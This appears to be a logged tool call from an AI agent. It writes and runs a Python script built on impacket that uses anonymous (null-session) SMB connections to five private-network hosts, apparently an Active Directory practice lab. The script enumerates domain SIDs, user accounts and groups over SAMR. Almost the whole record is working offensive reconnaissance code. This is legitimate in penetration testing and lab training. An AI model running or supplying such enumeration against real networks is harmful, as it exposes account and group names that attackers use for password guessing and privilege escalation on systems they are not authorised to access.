# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 5 台主机做空会话 SAMR 域/用户/组枚举","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/samr6.py \u003c\u003c'PY'\nfrom impacket.dcerpc.v5 import transport, samr\nhosts=['192.168.56.11','192.168.56.10','192.168.56.12','192.168.56.22','192.168.56.23']\nfor ip in hosts:\n    print('='*66); print('[SAMR]', ip)\n    try:\n        t=transport.SMBTransport(ip,445,r'\\samr','','','')\n        d=t.get_dce_rpc(); d.connect(); d.bind(samr.MSRPC_UUID_SAMR)\n        try:\n            sh=samr.hSamrConnect5(d, '\\\\%s\\x00'%ip, samr.SAM_SERVER_ENUMERATE_DOMAINS | samr.SAM_SERVER_LOOKUP_DOMAIN)['ServerHandle']\n        except Exception:\n            sh=samr.hSamrConnect(d, '\\\\%s\\x00'%ip)['ServerHandle']\n        dr=samr.hSamrEnumerateDomainsInSamServer(d, sh)\n        for dom in dr['Buffer']['Buffer']:\n            name=dom['Name'].rstrip('\\x00')\n            try:\n                sid=samr.hSamrLookupDomainInSamServer(d, sh, dom['Name'])['DomainId']\n                print(' domain %-10s sid=%s' % (name, sid.formatCanonical()))\n                dh=samr.hSamrOpenDomain(d, sh, domainId=sid)['DomainHandle']\n            except Exception as e:\n                print(' domain %-10s ERR %s' % (name, str(e)[:120])); continue\n            try:\n                uh=samr.hSamrEnumerateUsersInDomain(d, dh, samr.USER_NORMAL_ACCOUNT)\n                us=[(u['Name'].rstrip('\\x00'), u['RelativeId']) for u in uh['Buffer']['Buffer']]\n                print('  users(%d): %s' % (len(us), ', '.join('%s(%d)'%u for u in us)))\n            except Exception as e:\n                print('  users ERR:', str(e)[:140])\n            try:\n                gh=samr.hSamrEnumerateGroupsInDomain(d, dh)\n                gs=[(g['Name'].rstrip('\\x00'), g['RelativeId']) for g in gh['Buffer']['Buffer']]\n                print('  groups(%d): %s' % (len(gs), ', '.join('%s(%d)'%g for g in gs)))\n            except Exception as e:\n                print('  groups ERR:', str(e)[:140])\n    except Exception as e:\n        print(' connect ERR:', type(e).__name__, str(e)[:140])\nPY\npython3 /tmp/goad/samr6.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":240},"identifier":"samr_full_enum"}
```

